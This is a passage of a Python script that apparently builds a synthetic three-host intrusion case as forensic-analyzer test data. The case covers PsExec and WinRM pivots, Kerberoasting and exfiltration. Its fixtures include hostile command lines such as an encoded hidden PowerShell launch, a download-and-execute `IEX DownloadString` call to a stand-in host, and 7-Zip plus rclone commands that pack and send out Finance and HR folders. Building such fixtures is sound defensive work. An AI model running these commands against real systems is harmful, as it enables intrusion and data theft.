"""Build a synthetic THREE-host case that tells one coherent pivot story.

This is the multi-host counterpart of make_sample_collection.py. It emits three
complete, custody-valid collection packages under examples/sample-case/ —

    web-01  entry host, a DMZ web server: a malicious download is executed, beacons
            to C2, and a local account (svc_backup) is created. Its clock is set
            wrong: it runs 1h 00m 07s ahead, and it never synchronizes.
    db-02   reached FROM web-01 at 09:30 with PsExec over SMB: a network logon (4624,
            type 3) from web-01 as svc_backup, the PSEXESVC service installed two
            seconds later (7045, and 4697 naming svc_backup as the installer), then
            the dropper started by PSEXESVC.exe. web-01 recorded the source side: an
            explicit-credential logon (4648) for svc_backup against DB-02 (cifs/DB-02)
            from C:\\Users\\Public\\PsExec.exe, and its SMB session to DB-02:445 was
            still open at collection.
    dc-01   reached FROM db-02 at 09:50 with PowerShell remoting (WinRM): a network
            logon from db-02 as svc_backup, wsmprovhost.exe a second later, the dropper
            under it, and the WinRM session db-02 -> dc-01:5985 still open. db-02's
            4648 names DC-01 with an HTTP/ SPN from powershell.exe.

    Before that, at 09:35, web-01 tried PsExec against DC-01 directly. DC-01 records
    nothing (the DMZ cannot reach the domain controller), so the case lists it as a
    source-side lead, not a pivot.

Three threads stitch the hosts together for cross-host correlation:
  * shared C2  203.0.113.45         (RFC 5737 documentation range)
  * reused account  svc_backup
  * identical dropper SHA-1  A94A8FE5CCB19BA61C4C0873D391E987982FBBD3

Clocks: each manifest carries the offset the collector measured against the
collecting workstation over WinRM (OPS-WS-04). web-01's times are written the way its
own clock wrote them (an hour and seven seconds ahead); the analyzer corrects them.

Every address/host is RFC 5737 / RFC 2606 reserved-for-documentation. The
committed packages are byte-exact and hash-correct (see manifest.json each).

Run:  python examples/make_sample_case.py
"""

import hashlib
import json
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).resolve().parent / "sample-case"

C2 = "203.0.113.45"          # RFC 5737 TEST-NET-3
ACCOUNT = "svc_backup"       # reused across the pivot chain (a DOMAIN account: CORP\svc_backup)
DOMAIN = "CORP"              # the NetBIOS domain all three hosts belong to
DNS_DOMAIN = "corp.example"
DROPPER_SHA1 = "A94A8FE5CCB19BA61C4C0873D391E987982FBBD3"  # identical on all hosts
DROPPER_SHA256 = hashlib.sha256(b"afa-sample-dropper").hexdigest().upper()
DROPPER = "C:\\Users\\Public\\svchost.exe"
PSEXEC = "C:\\Users\\Public\\PsExec.exe"
POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
REFERENCE = "OPS-WS-04 (collector workstation)"

# host -> internal IP (each host's own address; a remote logon's src_ip points here)
HOST_IP = {"WEB-01": "192.0.2.11", "DB-02": "192.0.2.12", "DC-01": "192.0.2.13"}
# host -> (os caption, DomainRole: 3 = member server, 5 = primary domain controller)
HOST_ROLE = {"WEB-01": ("Windows Server 2022 Standard", 3),
             "DB-02": ("Windows Server 2022 Standard", 3),
             "DC-01": ("Windows Server 2022 Datacenter", 5)}

# How far each host's clock was from the reference when it recorded these events,
# in whole seconds as its event log would show them, and what the collector measured.
SKEW = {"WEB-01": 3607, "DB-02": 0, "DC-01": 0}
CLOCK = {
    "WEB-01": {"offset_seconds": 3607.012, "uncertainty_seconds": 0.018,
               "time_source": "Local CMOS Clock", "last_sync": "unspecified"},
    "DB-02": {"offset_seconds": 0.004, "uncertainty_seconds": 0.011,
              "time_source": "DC-01.corp.example", "last_sync": "5/2/2026 10:12:44 AM"},
    "DC-01": {"offset_seconds": -0.002, "uncertainty_seconds": 0.009,
              "time_source": "ntp.example.net", "last_sync": "5/2/2026 10:01:03 AM"},
}


def at(host: str, true_time: str) -> str:
    """The time as `host`'s own clock recorded it (true time + its skew)."""
    if not true_time or not SKEW[host]:
        return true_time
    t = datetime.strptime(true_time, "%Y-%m-%dT%H:%M:%SZ") + timedelta(seconds=SKEW[host])
    return t.strftime("%Y-%m-%dT%H:%M:%SZ")


def _e(ts, eid, host, detail, **kw):
    base = {"ts": at(host, ts), "event_id": eid, "channel": "Security", "computer": host,
            "user": "", "process": "", "parent_process": "", "cmdline": "",
            "dst_ip": "", "detail": detail,
            "logon_type": "", "src_ip": "", "src_host": "",
            "subject_user": "", "target_host": "", "target_info": "",
            "net_address": "", "service_name": "",
            "target_domain": "", "auth_package": "", "logon_process": "", "logon_id": "",
            "subject_logon_id": "", "task_name": "", "client_process_id": "", "rpc_locality": "",
            "account_hash": ""}
    base.update(kw)
    return base


def _logon(ts, host, src_host, account, logon_type="3", domain=DOMAIN,
           auth="NTLM", logon_process="NtLmSsp", logon_id="0x9a7f01"):
    """A 4624 successful logon arriving FROM another host (the lateral move), with the
    account's domain and the authentication package that names it local or domain."""
    how = f", {auth}" if auth else ""
    return _e(ts, 4624, host,
              f"An account was successfully logged on: {domain}\\{account} "
              f"(type {logon_type}{how}) from {src_host}",
              user=account, logon_type=logon_type, target_domain=domain, auth_package=auth,
              logon_process=logon_process, logon_id=logon_id,
              src_ip=HOST_IP[src_host], src_host=src_host)


def _explicit(ts, host, by, account, target, spn, image, domain=DOMAIN):
    """A 4648 on the SOURCE: credentials for `account` used against `target`."""
    return _e(ts, 4648, host,
              f"A logon was attempted using explicit credentials: {domain}\\{account} -> {target} "
              f"({spn}) by {image}",
              user=account, subject_user=by, target_host=target, target_info=spn, target_domain=domain,
              net_address=HOST_IP[target], process=image.split("\\")[-1], cmdline=image)


def _ticket(ts, dc, eid, account, src_host, service, enc="0x12"):
    """A Kerberos request on a domain controller: 4768 (the account's own ticket) or 4769 (one service)."""
    what = "A Kerberos authentication ticket (TGT) was requested" if eid == 4768 else "A Kerberos service ticket was requested"
    ip = HOST_IP.get(src_host, "192.0.2.40")
    return _e(ts, eid, dc, f"{what}: {account}@CORP.EXAMPLE for {service} from {ip}, encryption {enc}, status 0x0",
              user=f"{account}@CORP.EXAMPLE", target_info=service, src_ip=ip, status="0x0", encryption_type=enc)


def _service(ts, host, eid, name, image, account="LocalSystem", installed_by=""):
    """A service install: 7045 in the System log, 4697 in the Security log."""
    label = "A new service was installed" if eid == 7045 else "A service was installed in the system"
    return _e(ts, eid, host, f"{label}: {name} ({image})",
              channel="System" if eid == 7045 else "Security",
              user=account, service_name=name, cmdline=image,
              process=image.split("\\")[-1], subject_user=installed_by)


def _clock(host):
    return {"method": "winrm-roundtrip", "reference": REFERENCE, "samples": 5,
            "measured_at": "2026-05-02T10:30:00Z", **CLOCK[host]}


def _sm(ts, eid, host, detail, **kw):
    """One Sysmon row (sysmon.json). The normalizer fills any key not set here with ''."""
    r = {"ts": at(host, ts), "event_id": eid, "channel": "sysmon", "computer": host, "detail": detail}
    r.update(kw)
    return r


# --------------------------------------------------------------------------
# web-01 — the entry host (delivery + execution, like the WEB-03 sample)
# --------------------------------------------------------------------------
def web01():
    host = "WEB-01"
    events = [
        _e("2026-05-02T09:12:00Z", 4688, host, "encoded PowerShell",
           process="powershell.exe", cmdline="powershell -nop -w hidden -enc SQBFAFgA"),
        _e("2026-05-02T09:12:05Z", 4104, host,
           "ScriptBlock: IEX (New-Object Net.WebClient).DownloadString('http://cdn.example-update.test/a')",
           channel="Microsoft-Windows-PowerShell/Operational"),
        _service("2026-05-02T09:13:00Z", host, 7045, "FakeSvc", "C:\\Windows\\Temp\\f.exe"),
        _e("2026-05-02T09:16:00Z", 4720, host, f"A user account was created: {ACCOUNT}", user=ACCOUNT),
        _e("2026-05-02T09:18:00Z", 4698, host,
           "Scheduled task created: \\Updater -> C:\\Users\\Public\\svchost.exe"),
        # the source side of the PsExec pivot into DB-02 ...
        _explicit("2026-05-02T09:29:58Z", host, "jdoe", ACCOUNT, "DB-02", "cifs/DB-02", PSEXEC),
        # ... and an attempt at the domain controller that never reached it
        _explicit("2026-05-02T09:35:10Z", host, "jdoe", ACCOUNT, "DC-01", "cifs/DC-01", PSEXEC),
        _e("2026-05-02T09:40:00Z", 1102, host, "The audit log was cleared"),
    ]
    processes = [
        {"pid": 700, "ppid": 660, "name": "explorer.exe", "path": "C:\\Windows\\explorer.exe",
         "cmdline": "explorer.exe", "user": f"{host}\\jdoe", "created": at(host, "2026-05-02T08:00:00Z"),
         "hash": ""},
        {"pid": 2104, "ppid": 700, "name": "powershell.exe", "path": POWERSHELL,
         "cmdline": "powershell -nop -w hidden -enc SQBFAFgA", "user": f"{host}\\jdoe",
         "created": at(host, "2026-05-02T09:12:00Z"), "hash": ""},
        {"pid": 3320, "ppid": 2104, "name": "svchost.exe", "path": DROPPER,
         "cmdline": DROPPER, "user": f"{host}\\jdoe", "created": at(host, "2026-05-02T09:12:30Z"),
         "hash": ""},
    ]
    network = [
        {"proto": "tcp", "local": f"{HOST_IP[host]}:50112", "remote": f"{C2}:443",
         "state": "Established", "pid": 3320, "process": "svchost.exe"},
        {"proto": "tcp", "local": f"{HOST_IP[host]}:49822", "remote": f"{HOST_IP['DB-02']}:445",
         "state": "Established", "pid": 4, "process": "System"},
    ]
    users = [
        {"name": "jdoe", "enabled": True, "last_logon": at(host, "2026-05-02T08:00:00Z"), "groups": ""},
        {"name": ACCOUNT, "enabled": True, "last_logon": "", "groups": "Administrators"},
    ]
    services = [
        {"name": "FakeSvc", "display": "Windows Update Helper", "path": "C:\\Windows\\Temp\\f.exe",
         "start": "Auto", "state": "Running", "account": "LocalSystem"},
    ]
    programs = [
        {"name": "svchost.exe", "path": DROPPER, "sha1": DROPPER_SHA1,
         "first_run": at(host, "2026-05-02T09:12:30Z")},
    ]
    registry = [
        {"hive": "HKLM", "key": "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
         "value_name": "Updater", "value_data": DROPPER, "last_write": "", "category": "run"},
    ]
    browser = [
        {"type": "download", "url": "http://cdn.example-update.test/svchost.exe", "title": "svchost.exe",
         "timestamp": at(host, "2026-05-02T09:10:00Z"),
         "target_path": "C:\\Users\\jdoe\\Downloads\\svchost.exe", "browser": "Chrome"},
    ]
    filesystem = [
        {"path": "C:\\Users\\jdoe\\Downloads\\svchost.exe", "name": "svchost.exe",
         "created": at(host, "2026-05-02T09:10:05Z"), "modified": at(host, "2026-05-02T09:10:05Z"),
         "mft_modified": at(host, "2026-05-02T09:10:05Z"), "size": 73216, "is_directory": False},
        {"path": DROPPER, "name": "svchost.exe",
         "created": at(host, "2026-05-02T09:11:50Z"), "modified": at(host, "2026-05-02T09:11:50Z"),
         "mft_modified": at(host, "2026-05-02T09:11:50Z"), "size": 73216, "is_directory": False},
    ]
    prefetch = [
        {"name": "svchost.exe", "path": DROPPER, "run_count": 3,
         "last_run": at(host, "2026-05-02T09:30:00Z"), "first_run": at(host, "2026-05-02T09:12:30Z"),
         "prefetch_file": "SVCHOST.EXE-1A2B3C4D.pf"},
    ]
    shimcache = [
        {"position": 1, "name": "svchost.exe", "path": DROPPER,
         "last_modified": at(host, "2026-05-02T09:11:50Z"), "executed": True, "sha1": DROPPER_SHA1},
    ]
    # WEB-01 ran Sysmon: the image-load / in-memory telemetry Security auditing cannot give.
    # This single host exercises every Sysmon resolver; DB-02 and DC-01 ran no Sysmon, which
    # the case states plainly rather than treating as "clean".
    vendor_app = "C:\\Program Files\\VendorApp\\app.exe"
    sysmon = [
        _sm("2026-05-02T09:12:30Z", 1, host, f"Process created: {DROPPER} [powershell -enc] <- {POWERSHELL}",
            image=DROPPER, command_line=DROPPER, parent_image=POWERSHELL,
            original_file_name="cmd.exe", hashes=f"SHA256={DROPPER_SHA256}", sha256=DROPPER_SHA256),
        _sm("2026-05-02T09:13:30Z", 7, host,
            f"Image loaded: C:\\Users\\Public\\version.dll into {vendor_app} [signed=false Unavailable]",
            image=vendor_app, image_loaded="C:\\Users\\Public\\version.dll",
            signed="false", signature_status="Unavailable"),
        _sm("2026-05-02T09:14:00Z", 8, host, f"CreateRemoteThread: {DROPPER} -> lsass.exe (start 0x7FFE1A2B)",
            source_image=DROPPER, target_image="C:\\Windows\\System32\\lsass.exe",
            source_pid="3320", target_pid="612", start_address="0x7FFE1A2B"),
        _sm("2026-05-02T09:14:05Z", 10, host, f"ProcessAccess: {DROPPER} -> lsass.exe (access 0x1010)",
            source_image=DROPPER, target_image="C:\\Windows\\System32\\lsass.exe",
            source_pid="3320", target_pid="612", granted_access="0x1010",
            call_trace="C:\\Users\\Public\\svchost.exe+0x14a2"),
        _sm("2026-05-02T09:14:30Z", 25, host, f"Process tampering: {DROPPER} (Image is replaced)",
            image=DROPPER, tamper_type="Image is replaced"),
        _sm("2026-05-02T09:15:00Z", 3, host, f"Network connection: {DROPPER} -> {C2}:443 (tcp)",
            image=DROPPER, dest_ip=C2, dest_port="443", protocol="tcp", initiated="true"),
        _sm("2026-05-02T09:15:02Z", 22, host, f"DNS query: updates.example-c2.test by {DROPPER}",
            image=DROPPER, query_name="updates.example-c2.test", query_results=C2),
        _sm("2026-05-02T09:15:30Z", 2, host,
            "File creation time changed: C:\\Windows\\System32\\drivers\\x.sys",
            image=DROPPER, target_filename="C:\\Windows\\System32\\drivers\\x.sys",
            previous_creation_utc="2026-05-02 09:15:20.000", creation_utc="2009-07-14 01:14:21.000"),
        _sm("2026-05-02T09:16:00Z", 6, host, "Driver loaded: C:\\Windows\\Temp\\evil.sys [signed=false]",
            image_loaded="C:\\Windows\\Temp\\evil.sys", signed="false", signature_status="Unavailable"),
        _sm("2026-05-02T09:16:30Z", 9, host, f"Raw disk access: \\\\.\\C: by {DROPPER}",
            image=DROPPER, device="\\\\.\\C:"),
        _sm("2026-05-02T09:17:00Z", 15, host,
            f"Alternate data stream written: C:\\Users\\Public\\readme.txt:evil.exe by {DROPPER}",
            image=DROPPER, target_filename="C:\\Users\\Public\\readme.txt:evil.exe"),
        _sm("2026-05-02T09:18:30Z", 19, host, "WMI event filter Created: UpdaterFilter",
            wmi_operation="Created", wmi_name="UpdaterFilter",
            wmi_query="SELECT * FROM __InstanceModificationEvent WITHIN 60"),
    ]
    return host, {
        "events.json": events, "registry.json": registry, "processes.json": processes,
        "network.json": network, "users.json": users, "services.json": services,
        "programs.json": programs, "browser.json": browser, "filesystem.json": filesystem,
        "prefetch.json": prefetch, "shimcache.json": shimcache, "sysmon.json": sysmon,
    }


# --------------------------------------------------------------------------
# db-02 — reached FROM web-01 with PsExec over SMB
# --------------------------------------------------------------------------
def db02():
    host = "DB-02"
    events = [
        _logon("2026-05-02T09:30:00Z", host, "WEB-01", ACCOUNT, logon_type="3"),
        _service("2026-05-02T09:30:02Z", host, 7045, "PSEXESVC", "%SystemRoot%\\PSEXESVC.exe",
                 installed_by=f"{host}\\{ACCOUNT}"),
        _service("2026-05-02T09:30:02Z", host, 4697, "PSEXESVC", "%SystemRoot%\\PSEXESVC.exe",
                 installed_by=ACCOUNT),
        _e("2026-05-02T09:30:03Z", 4688, host, "PsExec service started", process="PSEXESVC.exe",
           parent_process="services.exe", cmdline="C:\\Windows\\PSEXESVC.exe"),
        _e("2026-05-02T09:31:00Z", 4688, host, "dropper executed", process="svchost.exe",
           parent_process="PSEXESVC.exe", cmdline=DROPPER),
        _service("2026-05-02T09:33:00Z", host, 7045, "FakeSvc", DROPPER),
        # the source side of the WinRM pivot into DC-01
        _explicit("2026-05-02T09:49:59Z", host, ACCOUNT, ACCOUNT, "DC-01", "HTTP/DC-01", POWERSHELL),
        # v2.9: the shared folders packed with a password, then sent out by a renamed rclone
        _e("2026-05-02T09:53:00Z", 4688, host, "7-Zip started", process="7z.exe", parent_process="cmd.exe", user=ACCOUNT,
           cmdline="\"C:\\Program Files\\7-Zip\\7z.exe\" a -pSAMPLE -v2g C:\\ProgramData\\sync\\f.7z D:\\Finance D:\\HR"),
        _e("2026-05-02T10:01:30Z", 4688, host, "copy tool started", process="svcsync.exe", parent_process="cmd.exe", user=ACCOUNT,
           cmdline=f"{RCLONE} copy C:\\ProgramData\\sync store:in --config C:\\ProgramData\\sync\\rclone.conf --transfers 8"),
    ]
    processes = [
        {"pid": 5210, "ppid": 5100, "name": "svchost.exe", "path": DROPPER,
         "cmdline": DROPPER, "user": f"{host}\\{ACCOUNT}", "created": "2026-05-02T09:31:00Z", "hash": ""},
        {"pid": 5400, "ppid": 5210, "name": "powershell.exe", "path": POWERSHELL,
         "cmdline": "powershell.exe -Command Invoke-Command -ComputerName DC-01 -Credential $cred "
                    "-FilePath C:\\Users\\Public\\deploy.ps1",
         "user": f"{host}\\{ACCOUNT}", "created": "2026-05-02T09:49:58Z", "hash": ""},
    ]
    network = [
        {"proto": "tcp", "local": f"{HOST_IP[host]}:51020", "remote": f"{C2}:443",
         "state": "Established", "pid": 5210, "process": "svchost.exe"},
        {"proto": "tcp", "local": f"{HOST_IP[host]}:445", "remote": f"{HOST_IP['WEB-01']}:49822",
         "state": "Established", "pid": 4, "process": "System"},
        {"proto": "tcp", "local": f"{HOST_IP[host]}:50211", "remote": f"{HOST_IP['DC-01']}:5985",
         "state": "Established", "pid": 5400, "process": "powershell.exe"},
    ]
    users = [
        {"name": "dbadmin", "enabled": True, "last_logon": "2026-05-02T07:00:00Z", "groups": ""},
        {"name": ACCOUNT, "enabled": True, "last_logon": "2026-05-02T09:30:00Z", "groups": "Administrators"},
    ]
    programs = [
        {"name": "svchost.exe", "path": DROPPER, "sha1": DROPPER_SHA1, "first_run": "2026-05-02T09:31:00Z"},
    ]
    registry = [
        {"hive": "HKLM", "key": "SYSTEM\\CurrentControlSet\\Services\\FakeSvc",
         "value_name": "ImagePath", "value_data": DROPPER, "last_write": "", "category": "service"},
    ]
    prefetch = [
        {"name": "svchost.exe", "path": DROPPER, "run_count": 1,
         "last_run": "2026-05-02T09:31:00Z", "first_run": "2026-05-02T09:31:00Z",
         "prefetch_file": "SVCHOST.EXE-2B3C4D5E.pf"},
    ]
    shimcache = [
        {"position": 1, "name": "svchost.exe", "path": DROPPER,
         "last_modified": "2026-05-02T09:30:40Z", "executed": True, "sha1": DROPPER_SHA1},
    ]
    # DB-02 also ran Sysmon: PSEXESVC runs on the TARGET of a PsExec pivot and opens its
    # named pipe here, corroborating the SMB/admin-shares lateral move into DB-02.
    sysmon = [
        _sm("2026-05-02T09:30:03Z", 17, host, "Named pipe created: \\\\.\\pipe\\PSEXESVC by PSEXESVC.exe",
            image="C:\\Windows\\PSEXESVC.exe", pipe_name="\\\\.\\pipe\\PSEXESVC"),
    ]
    return host, {
        "events.json": events, "registry.json": registry, "processes.json": processes,
        "network.json": network, "users.json": users, "programs.json": programs,
        "prefetch.json": prefetch, "shimcache.json": shimcache, "sysmon.json": sysmon,
    }


# --------------------------------------------------------------------------
# dc-01 — reached FROM db-02 with PowerShell remoting (WinRM), plus WMI persistence
# --------------------------------------------------------------------------
def dc01():
    host = "DC-01"
    events = [
        _e("2026-05-02T06:00:00Z", 4624, host, "An account was successfully logged on: CORP\\Administrator (type 2, Kerberos)",
           user="Administrator", logon_type="2", target_domain=DOMAIN, auth_package="Kerberos", logon_process="Kerberos"),
        # reached from DB-02 by WinRM: in a domain that authenticates with Kerberos
        _logon("2026-05-02T09:50:00Z", host, "DB-02", ACCOUNT, logon_type="3",
               auth="Kerberos", logon_process="Kerberos"),
        _e("2026-05-02T09:50:01Z", 4688, host, "WinRM plugin host started", process="wsmprovhost.exe",
           parent_process="svchost.exe", cmdline="C:\\Windows\\system32\\wsmprovhost.exe -Embedding"),
        _e("2026-05-02T09:51:00Z", 4688, host, "dropper executed", process="svchost.exe",
           parent_process="wsmprovhost.exe", cmdline=DROPPER),
        _e("2026-05-02T09:55:00Z", 4720, host, f"A user account was created: {ACCOUNT}2", user=f"{ACCOUNT}2"),
        # v2.9, what only a domain controller records. Kerberoasting from web-01: one account,
        # RC4 tickets for six service accounts in under a minute, four of which get AES in normal use
        *[_ticket(f"2026-05-02T08:0{2 + i}:00Z", host, 4769, "appsvc", "OPS-APP-07", svc, enc="0x12")
          for i, svc in enumerate(("svc_sql", "svc_web", "svc_report", "svc_scan"))],
        *[_ticket(f"2026-05-02T09:22:{4 + 6 * i:02d}Z", host, 4769, "jdoe", "WEB-01", svc, enc="0x17")
          for i, svc in enumerate(("svc_sql", "svc_web", "svc_report", "svc_scan", "svc_print", ACCOUNT))],
        # the tickets behind db-02 -> dc-01, and one for a file server nobody has collected
        _ticket("2026-05-02T09:48:10Z", host, 4768, ACCOUNT, "DB-02", "krbtgt"),
        _ticket("2026-05-02T09:48:30Z", host, 4769, ACCOUNT, "DB-02", "FS-03$"),
        _ticket("2026-05-02T09:49:59Z", host, 4769, ACCOUNT, "DB-02", "DC-01$"),
        # the new account goes into Domain Admins, then svc_backup replicates the directory
        _e("2026-05-02T09:56:00Z", 4728, host,
           f"A member was added to a security-enabled global group: CORP\\{ACCOUNT}2 -> Domain Admins",
           user=f"CORP\\{ACCOUNT}2", target_info="Domain Admins", target_domain=DOMAIN, subject_user=ACCOUNT,
           properties="TargetSid=S-1-5-21-1004336348-1177238915-682003330-512"),
        _e("2026-05-02T09:57:30Z", 4662, host,
           f"An operation was performed on an object: DC=corp,DC=example by {ACCOUNT} "
           "(replication rights: DS-Replication-Get-Changes, DS-Replication-Get-Changes-All)",
           user=ACCOUNT, subject_user=ACCOUNT, target_domain=DOMAIN, target_info="DC=corp,DC=example",
           subject_logon_id="0x9a7f01",
           properties="{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2} {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"),
    ]
    processes = [
        {"pid": 6120, "ppid": 6000, "name": "svchost.exe", "path": DROPPER,
         "cmdline": DROPPER, "user": f"{host}\\{ACCOUNT}", "created": "2026-05-02T09:51:00Z", "hash": ""},
    ]
    network = [
        {"proto": "tcp", "local": f"{HOST_IP[host]}:52044", "remote": f"{C2}:443",
         "state": "Established", "pid": 6120, "process": "svchost.exe"},
        {"proto": "tcp", "local": f"{HOST_IP[host]}:5985", "remote": f"{HOST_IP['DB-02']}:50211",
         "state": "Established", "pid": 4, "process": "System"},
    ]
    users = [
        {"name": "Administrator", "enabled": True, "last_logon": "2026-05-02T06:00:00Z", "groups": "Administrators"},
        {"name": ACCOUNT, "enabled": True, "last_logon": "2026-05-02T09:50:00Z", "groups": "Administrators"},
    ]
    services = [
        {"name": "FakeSvc", "display": "Windows Update Helper", "path": DROPPER,
         "start": "Auto", "state": "Running", "account": "LocalSystem"},
    ]
    programs = [
        {"name": "svchost.exe", "path": DROPPER, "sha1": DROPPER_SHA1, "first_run": "2026-05-02T09:51:00Z"},
    ]
    registry = [
        {"hive": "HKLM", "key": "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
         "value_name": "Updater", "value_data": DROPPER, "last_write": "", "category": "run"},
    ]
    prefetch = [
        {"name": "svchost.exe", "path": DROPPER, "run_count": 2,
         "last_run": "2026-05-02T10:00:00Z", "first_run": "2026-05-02T09:51:00Z",
         "prefetch_file": "SVCHOST.EXE-3C4D5E6F.pf"},
    ]
    shimcache = [
        {"position": 1, "name": "svchost.exe", "path": DROPPER,
         "last_modified": "2026-05-02T09:50:40Z", "executed": True, "sha1": DROPPER_SHA1},
    ]
    wmi = [
        {"filter_name": "WinUpdateFilter", "consumer_name": "WinUpdateConsumer",
         "consumer_type": "CommandLineEventConsumer",
         "query": "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE "
                  "TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'",
         "command": DROPPER},
    ]
    return host, {
        "events.json": events, "registry.json": registry, "processes.json": processes,
        "network.json": network, "users.json": users, "services.json": services,
        "programs.json": programs, "prefetch.json": prefetch, "shimcache.json": shimcache,
        "wmi.json": wmi,
    }


FIRST_DAYS = {"WEB-01": (365, "2025-05-02T10:30:00Z")}      # host: the days its collection asked for, and where that window begins


def build_coverage(host: str, events: list, sysmon_events: list | None = None) -> dict:
    """What the collection reached. Everything is complete for the window except DC-01's
    4624: a domain controller writes thousands of logons an hour, so the per-ID cap is hit
    and full coverage reaches back only a few hours — still well before the 09:50 pivot, so
    the finding stands; coverage states the boundary rather than leaving a silent gap."""
    os_cap, role = HOST_ROLE[host]
    # WEB-01 was the first host of the investigation, and a first host is read 365 days back: the beginning of the intrusion is looked
    # for there. Its own logs begin on 2026-04-18, so that is where the reading ends. The other hosts were read seven days back.
    days, start = FIRST_DAYS.get(host, (7, "2026-04-25T10:30:00Z"))
    logs = {"Security": 180000 if role == 5 else 42000, "System": 9000,
            "Microsoft-Windows-PowerShell/Operational": 3400,
            "Microsoft-Windows-TerminalServices-RDPClient/Operational": 40,
            "Microsoft-Windows-TaskScheduler/Operational": 600}
    log_rows = [{"log": lg, "enabled": True, "record_count": n, "file_size": n * 900,
                 "max_size": 20971520, "mode": "Circular",
                 "oldest_record": "2026-04-18T02:00:00Z", "error": ""} for lg, n in logs.items()]
    by_id = {}
    for e in events:
        by_id.setdefault((e["channel"], e["event_id"]), 0)
        by_id[(e["channel"], e["event_id"])] += 1
    ev_rows = []
    for (lg, eid), kept in sorted(by_id.items()):
        row = {"log": lg, "event_id": eid, "window_start": start,
               "note": "", "read": kept, "kept": kept, "complete": True, "complete_since": "",
               "first_of_combination": 0, "repeats_not_kept": 0, "computer_accounts_counted": 0,
               "self_skipped": 0, "oldest_read": "2026-04-25T11:02:00Z",
               "newest_read": at(host, "2026-05-02T10:29:00Z"), "server_filter": True,
               "error": "", "repeats": []}
        if host == "DC-01" and eid == 4624:   # the busy-host case
            row.update(complete=False, read=5000, kept=2000, complete_since="2026-05-02T06:10:00Z",
                       first_of_combination=140, repeats_not_kept=2860, computer_accounts_counted=1870,
                       note="logons by SYSTEM, LOCAL SERVICE, NETWORK SERVICE and ANONYMOUS LOGON are not read; "
                            "logons by computer accounts (names ending in $) are counted, not kept",
                       repeats=[{"account": "monitor", "domain": "CORP", "logon_type": "3",
                                 "src_ip": "192.0.2.40", "src_host": "OPS-APP-07", "auth_package": "Kerberos",
                                 "count": 910, "first": "2026-04-25T11:05:00Z", "last": "2026-05-02T06:09:30Z"},
                                {"account": "svc_sql", "domain": "CORP", "logon_type": "3",
                                 "src_ip": "192.0.2.12", "src_host": "DB-02", "auth_package": "Kerberos",
                                 "count": 430, "first": "2026-04-25T12:00:00Z", "last": "2026-05-02T05:55:00Z"}])
        ev_rows.append(row)
    return {"window_days": days, "window_start": start, "max_events": 2000,
            "logs": log_rows, "events": ev_rows,
            "audit_policy": [
                {"subcategory": "Logon", "guid": "{0CCE9215-69AE-11D9-BED3-505054503030}",
                 "setting": "Success and Failure", "value": "3"},
                {"subcategory": "Process Creation", "guid": "{0CCE922B-69AE-11D9-BED3-505054503030}",
                 "setting": "Success", "value": "1"},
                {"subcategory": "Other Object Access Events", "guid": "{0CCE9227-69AE-11D9-BED3-505054503030}",
                 "setting": "Success and Failure", "value": "3"},
                {"subcategory": "Security System Extension", "guid": "{0CCE9211-69AE-11D9-BED3-505054503030}",
                 "setting": "Success", "value": "1"}],
            "process_command_line": True, "script_block_logging": True,
            "sysmon_present": bool(sysmon_events), "sysmon_events_collected": len(sysmon_events or [])}


# v2.8: each event carries its EventRecordID, numbered per log in the order the host wrote
# them (a real log interleaves other events, hence the gaps). These are synthetic, so the
# packages carry no raw .evtx: a finding cites "Security log #48217", the row's number in
# the host's own log, never a file that does not exist.
RECORD_BASE = {"Security": 48210, "System": 2140, "Microsoft-Windows-PowerShell/Operational": 910}


def with_record_ids(events: list[dict], host: str) -> list[dict]:
    import sys
    sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
    from afa import timeutil
    out = [dict(e) for e in events]
    count: dict[str, int] = {}
    for e in sorted(out, key=lambda x: timeutil.key(x.get("ts"))):
        ch = e.get("channel") or "Security"
        n = count.get(ch, 0)
        e["record_id"] = RECORD_BASE.get(ch, 300) + 7 * n + sum(map(ord, host)) % 50
        count[ch] = n + 1
    return out


# v2.9: what the collector copies and scans. All synthetic: the binary files are built by
# examples/synthetic_files.py, the note's text is invented, and every address is documentation space.
RCLONE = "C:\\ProgramData\\sync\\svcsync.exe"
SVC_SID = "S-1-5-21-1004336348-1177238915-682003330-1612"
RCLONE_SHA1 = hashlib.sha1(b"afa-sample-rclone").hexdigest()
NOTE = "HOW_TO_RESTORE_FILES.txt"


def _src(source, location, state="read", count=1, detail="", method=""):
    return {"source": source, "location": location, "state": state, "count": count, "denied_items": 0,
            "method": method, "detail": detail}


def _scan(**kw):
    base = {"complete": True, "seconds": 41.7, "budget_seconds": 120, "roots": ["D:\\", "C:\\Users", "C:\\ProgramData"],
            "skipped": ["C:\\Windows"], "files": 84211, "folders": 9120, "folders_left": 0, "folders_denied": 0,
            "folders_failed": 0, "first_error": "", "archives": [], "archive_count": 0, "named": [],
            "appended_extensions": [], "repeated_files": [{"name": "LICENSE.txt", "size": 1071, "folders": 41,
             "first_created": "2025-11-04T08:00:00Z", "last_created": "2026-03-02T11:20:00Z",
             "sample": "C:\\Program Files\\App\\lib\\LICENSE.txt", "sha256": "", "text": ""}], "extensions": []}
    base.update(kw)
    return base


def live_memory(host: str) -> dict:
    """The live memory tier as collector 2.11 writes it: what is mapped, never what memory holds."""
    def proc(pid, name, path, created, regions=(), odd=(), threads=8):
        return {"pid": pid, "name": name, "path": path, "created": at(host, created), "complete": True, "module_count": 3, "modules_unnamed": 0,
                "exec_regions": len(regions), "exec_bytes": sum(r["size"] for r in regions), "exec_writable": sum("write" in r["protect"] for r in regions),
                "regions": list(regions), "threads_listed": threads, "threads_read": threads, "threads_refused": 0, "threads_not_reached": 0, "threads_unmapped": 0, "odd_threads": list(odd)}

    def region(base, size, protect="execute/read/write"):
        return {"base": base, "size": size, "type": "private", "protect": protect, "allocated_as": "execute/read/write"}
    w = "C:\\Windows\\System32\\"
    return {"asked_seconds": 120, "seconds": 6.4, "complete": True, "read_at": at(host, "2026-05-02T10:29:40Z"), "processes_listed": 5, "processes_read": 3,
